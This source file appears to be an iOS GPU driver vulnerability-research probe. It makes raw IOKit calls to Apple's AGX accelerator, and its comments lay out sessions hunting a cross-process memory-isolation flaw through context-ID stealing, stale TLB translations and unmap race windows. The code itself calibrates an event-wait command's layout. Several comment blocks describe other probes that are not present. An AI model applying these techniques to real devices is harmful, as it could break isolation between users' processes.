// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// UNMAP_ALIGN — Session 20 step 2.
//
// Session 16 established sel 9 returns in ~0.07ms because unmap is QUEUED and
// committed later (AGXUAT::queueUnmap -> commitUnmaps). So a concurrency window
// aligned to the sel 9 RETURN is aligned to the wrong event.
//
// Public work supplies the missing lever: a single sel 11 {rid, 5}
// (make-resident) can force the unified commitUnmaps to fire. Also sel 11 is
// set_resource_purgeable: modes 1..4 do NOT tear down the GVA, only mode 5 is
// make-resident.
//
// This probe first CALIBRATES those ABI facts on T8150 (we have never called
// sel 11 at all in any prior probe), then measures whether the unmap commit is
// observable as a latency step, which is what a real race window needs.
//
// All resources here are ordinary Metal buffers plus one raw sel 8 resource, so
// we can compare tracked vs untracked residency directly.


// SEL11_ABI — brute-force the sel 11 signature on T8150.
// 0xe00002c2 means argument count/size mismatch, NOT unsupported. So sweep
// scalar counts x struct sizes and find the accepted combination.
// MEMORY. SignalEvent(3) is clean but reads nothing; AGXCL replay reads but
// faults every time. G18P accepts only ids 2/3/4. id=4 returns o0=2, i.e. it IS
// recognised but our parameters are wrong. Decode it.
//
// Sweep command_size and the payload layout for id=4, and also id=2 with a
// correct-looking event layout, watching o0 and latency.

// WAIT_CLEAN — Session 20 breakthrough.
//
// id4_abi just proved that G18P command id=2 IS the event-wait command; our
// earlier "not a threshold wait" conclusion was WRONG because we copied
// SignalEvent's field layout (handle at cmd+8). The sweep shows:
//   handle at payload+0  (cmd+8)  -> blocks 10.756s  (invalid handle -> timeout)
//   handle at payload+4  (cmd+12) -> 33us clean
//   handle at payload+8  (cmd+16) -> 31us clean
//   handle at payload+12 (cmd+20) -> 24us clean
//   handle at payload+16 (cmd+24) -> 21us clean
// So the real handle field is NOT cmd+8. Now determine the exact layout and
// verify the THRESHOLD semantics that the clean recipe needs:
//   (a) pre-satisfied threshold  -> must early-exit (fast, no pool_alloc)
//   (b) threshold ABOVE current  -> must take the full path, then satisfy fast
//       when we signal (this is the clean occupancy carrier)
//   (c) threshold -1             -> real path, never satisfies (positive control)
//
// We test handle at cmd+12 with threshold at cmd+16 (u64), which matches a
// {id,size,pad,handle,threshold} shape, and also the alternative
// {id,size,handle,pad,threshold} to disambiguate.

struct R { kern_return_t kr; uint64_t o0; double us; };

static R submitRaw(RawConn* rc, uint32_t id, uint32_t size, const uint8_t* body24){
    uint8_t* a=(uint8_t*)rc->vaA; memset(a,0,0x2000);
    *(uint32_t*)(a+0)=id; *(uint32_t*)(a+4)=size;
    memcpy(a+8,body24,size-8);
    uint8_t* b=(uint8_t*)rc->vaB; memset(b,0,0x1000);
    *(uint32_t*)(b+8)=1; *(uint32_t*)(b+12)=0xc0000001;
    *(uint32_t*)(b+0x10)=0; *(uint32_t*)(b+0x14)=size;
    uint8_t rec[0x40]={0}; *(uint32_t*)rec=rc->ridA; *(uint32_t*)(rec+4)=rc->ridB;
    uint64_t si[4]={rc->qid,0,1,0x40}; uint64_t so[1]={0}; uint32_t soc=1;
    double t0=nowUs();
    kern_return_t kr=IOConnectCallMethod(rc->c,25,si,4,rec,0x40,so,&soc,NULL,NULL);
    R r={kr,so[0],nowUs()-t0};
    return r;
}

static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"wait_clean.log"] UTF8String],"w");
    logline("WAIT_CLEAN begin — verify threshold semantics with the CORRECT handle field\n");
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!dev||!svc){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    RawConn rc;
    if(openRaw(svc,&rc)!=0){logline("openRaw fail\n");fclose(lf);_exit(1);}
    id<MTLSharedEvent> ev=[dev newSharedEvent];
    uint32_t port=*(uint32_t*)((char*)(__bridge void*)ev+8);
    logline("port=%u ridA=%u ridB=%u rec=%llu\n",port,rc.ridA,rc.ridB,(unsigned long long)r0);

    // Layout L1: cmd+8=pad, cmd+12=handle, cmd+16=u64 threshold  (size 0x18)
    // Layout L2: cmd+8=handle, cmd+12=pad, cmd+16=u64 threshold  (already known bad)
    // Layout L3: cmd+12=handle, cmd+16=u32 thrLo, cmd+20=u32 thrHi (same as L1 bits)
    ev.signaledValue=0;
    usleep(5000);

    // (a) PRE-SATISFIED: threshold 0 while current value is 0 -> expect fast early-exit
    for(int i=0;i<5;i++){
        uint8_t b[0x20]={0};
        *(uint32_t*)(b+4)=port;        // cmd+12
        *(uint64_t*)(b+8)=0;           // cmd+16 threshold = 0 (pre-satisfied)
        R r=submitRaw(&rc,2,0x18,b);
        logline("PRESAT L1 i=%d kr=%#x o0=%llu %.1fus\n",i,r.kr,(unsigned long long)r.o0,r.us);
    }

    // (b) THRESHOLD ABOVE CURRENT: must take full path; signal right after.
    logline("--- stepping threshold (clean recipe) ---\n");
    double lat[40]; int ok=0;
    uint64_t recA=readRecoveryCount();
    for(int k=1;k<=40;k++){
        uint64_t T=(uint64_t)k*0x1000;
        uint8_t b[0x20]={0};
        *(uint32_t*)(b+4)=port;
        *(uint64_t*)(b+8)=T;
        // pre-arm signaller: sel25 blocks on T8150
        __block id<MTLSharedEvent> e=ev; __block uint64_t Tv=T;
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INTERACTIVE,0),^{
            for(volatile int i=0;i<300;i++){}
            e.signaledValue=Tv;
        });
        R r=submitRaw(&rc,2,0x18,b);
        lat[k-1]=r.us;
        if(r.kr==0&&r.o0==0) ok++;
        else if(k<=3) logline("  step k=%d kr=%#x o0=%llu %.1fus\n",k,r.kr,(unsigned long long)r.o0,r.us);
        ev.signaledValue=T;
    }
    uint64_t recB=readRecoveryCount();
    double mn=1e18,mx=0,sm=0; int fast=0,slow=0;
    for(int i=0;i<40;i++){ if(lat[i]<mn)mn=lat[i]; if(lat[i]>mx)mx=lat[i]; sm+=lat[i];
                           if(lat[i]<30)fast++; else if(lat[i]>60)slow++; }
    logline("STEPPING ok=%d/40 min=%.1f max=%.1f avg=%.1fus fast(<30)=%d slow(>60)=%d recDelta=%lld\n",
            ok,mn,mx,sm/40,fast,slow,(long long)(recB-recA));

    // (c) POSITIVE CONTROL: threshold -1, single submit, pre-armed rescue
    {
        uint8_t b[0x20]={0};
        *(uint32_t*)(b+4)=port;
        *(uint64_t*)(b+8)=0xffffffffffffffffULL;
        __block id<MTLSharedEvent> e=ev;
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INTERACTIVE,0),^{
            usleep(25000); e.signaledValue=0x7fffffffffffffffULL;
        });
        uint64_t recE=readRecoveryCount();
        R r=submitRaw(&rc,2,0x18,b);
        ev.signaledValue=0x7fffffffffffffffULL;
        usleep(200000);
        uint64_t recF=readRecoveryCount();
        logline("UNSAT(-1) kr=%#x o0=%llu %.1fus recDelta=%lld\n",
                r.kr,(unsigned long long)r.o0,r.us,(long long)(recF-recE));
    }
    uint64_t rZ=readRecoveryCount();
    logline("FINAL recovery=%llu totalDelta=%lld\n",(unsigned long long)rZ,(long long)(rZ-r0));
    logline("WAIT_CLEAN done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
